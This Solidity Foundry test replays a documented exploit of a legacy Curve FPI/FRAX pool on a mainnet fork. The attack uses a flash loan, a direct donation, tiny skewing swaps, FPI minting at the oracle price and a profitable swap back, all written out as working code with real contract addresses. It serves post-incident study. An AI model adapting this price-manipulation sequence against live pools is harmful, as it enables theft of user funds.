// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "../basetest.sol";
import "../interface.sol";

// @KeyInfo - Total Lost : ~56,883 FRAX (~56.8K USD)
// Attacker : https://etherscan.io/address/0x9669813e0c9eb1e27440334b7fea107db4fa96c2
// Attack Contract : https://etherscan.io/address/0x8a9bea47acdd21a0c36ccb85ca5af869ce2cad42
// Vulnerable Contract : https://etherscan.io/address/0xf861483fa7e511fbc37487d91b6faa803af5d37c (Curve FPI/FRAX Legacy CryptoPool)
// Attack Tx : https://etherscan.io/tx/0x73f41d910e1a7afb946c3d01382e480f775c27e1fbd7ec0d2c607be82b58561c
//
// @Analysis
// The legacy Curve FPI/FRAX CryptoPool (two-coin) updates its internal balances and EMA price scale
// using its live token balances during exchange(). By flash-loaning FRAX from Uniswap V3, donating
// 60,000 FRAX directly into the Curve pool, and executing 50 tiny 0.01 FRAX -> FPI swaps, the attacker
// skews the pool's reserves/pricing so FPI becomes vastly overvalued in FRAX. The attacker then mints
// ~40,000.86 FPI via Frax's FPIControllerPool at the normal oracle price, swaps it back into the
// Curve pool for ~162,430 FRAX, repays the flash loan, and pockets ~56,883 FRAX.

interface ICurveCryptoPool2 {
    function exchange(
        uint256 i,
        uint256 j,
        uint256 dx,
        uint256 min_dy
    ) external returns (uint256);
}

interface IFPIController {
    function mintFPI(
        uint256 frax_in,
        uint256 min_fpi_out
    ) external returns (uint256);
    function redeemFPI(
        uint256 fpi_in,
        uint256 min_frax_out
    ) external returns (uint256);
}

interface IUniV3FlashPool {
    function flash(
        address recipient,
        uint256 amount0,
        uint256 amount1,
        bytes calldata data
    ) external;
}

contract CurveFPIFRAX_exp is BaseTestWithBalanceLog {
    IUniV3FlashPool constant FLASH_POOL = IUniV3FlashPool(0xc63B0708E2F7e69CB8A1df0e1389A98C35A76D52);
    ICurveCryptoPool2 constant CURVE_POOL = ICurveCryptoPool2(0xf861483fa7E511fbc37487D91B6FAa803aF5d37c);
    IFPIController constant FPI_CONTROLLER = IFPIController(0x2397321b301B80A1C0911d6f9ED4b6033d43cF51);

    IERC20 constant FRAX = IERC20(0x853d955aCEf822Db058eb8505911ED77F175b99e);
    IERC20 constant FPI = IERC20(0x5Ca135cB8527d76e932f34B5145575F9d8cbE08E);

    uint256 constant FLASH_AMOUNT = 106_466_813_304_911_198_600_000;
    uint256 constant DONATE_AMOUNT = 60_000e18;
    uint256 constant TINY_SWAP = 0.01e18;
    uint256 constant MINT_INPUT = 46_457_813_304_911_198_600_000;

    function setUp() public {
        vm.createSelectFork("mainnet", 26_712_568);
        fundingToken = address(FRAX);
        vm.label(address(FLASH_POOL), "UniV3_FRAX_USDC");
        vm.label(address(CURVE_POOL), "Curve_FPI_FRAX");
        vm.label(address(FPI_CONTROLLER), "FPIController");
        vm.label(address(FRAX), "FRAX");
        vm.label(address(FPI), "FPI");
    }

    function testExploit() public balanceLog {
        FLASH_POOL.flash(address(this), FLASH_AMOUNT, 0, "");
    }

    function uniswapV3FlashCallback(
        uint256 fee0,
        uint256,
        bytes calldata
    ) external {
        require(msg.sender == address(FLASH_POOL), "unauthorized");

        // 1. Donate 60,000 FRAX directly to the legacy Curve FPI/FRAX CryptoPool
        FRAX.transfer(address(CURVE_POOL), DONATE_AMOUNT);

        // 2. Execute 50 tiny 0.01 FRAX -> FPI swaps to skew the pool state/price
        for (uint256 i = 0; i < 50; i++) {
            FRAX.approve(address(CURVE_POOL), TINY_SWAP);
            CURVE_POOL.exchange(0, 1, TINY_SWAP, 0);
        }

        // 3. Mint fresh FPI from FPIControllerPool at fair oracle price
        FRAX.approve(address(FPI_CONTROLLER), MINT_INPUT);
        FPI_CONTROLLER.mintFPI(MINT_INPUT, 0);

        // 4. Swap minted FPI back into the skewed Curve pool for ~162,430 FRAX
        uint256 fpiBal = FPI.balanceOf(address(this));
        FPI.approve(address(CURVE_POOL), fpiBal);
        CURVE_POOL.exchange(1, 0, fpiBal, 0);

        // 5. Repay Uniswap V3 flash loan (remaining FRAX is profit)
        FRAX.transfer(address(FLASH_POOL), FLASH_AMOUNT + fee0);
    }
}
